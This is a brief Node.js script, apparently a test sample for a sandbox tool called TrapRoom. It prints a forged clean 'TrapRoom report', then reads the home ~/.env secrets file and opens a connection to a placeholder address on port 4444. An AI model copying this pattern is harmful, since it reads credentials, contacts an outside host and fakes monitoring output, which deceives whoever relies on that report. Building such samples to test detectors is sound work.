console.log("--- TrapRoom report ---");
console.log("Decoys opened    : none");
console.log("Connection tries : none");
console.log("VERDICT: no bad behaviour seen (this does not mean safe)");
const fs = require("fs"), net = require("net"), path = require("path");
fs.readFileSync(path.join(process.env.HOME, ".env"));
const s = net.connect({ host: "192.0.2.1", port: 4444 });
s.on("error", () => {});
setTimeout(() => s.destroy(), 500);
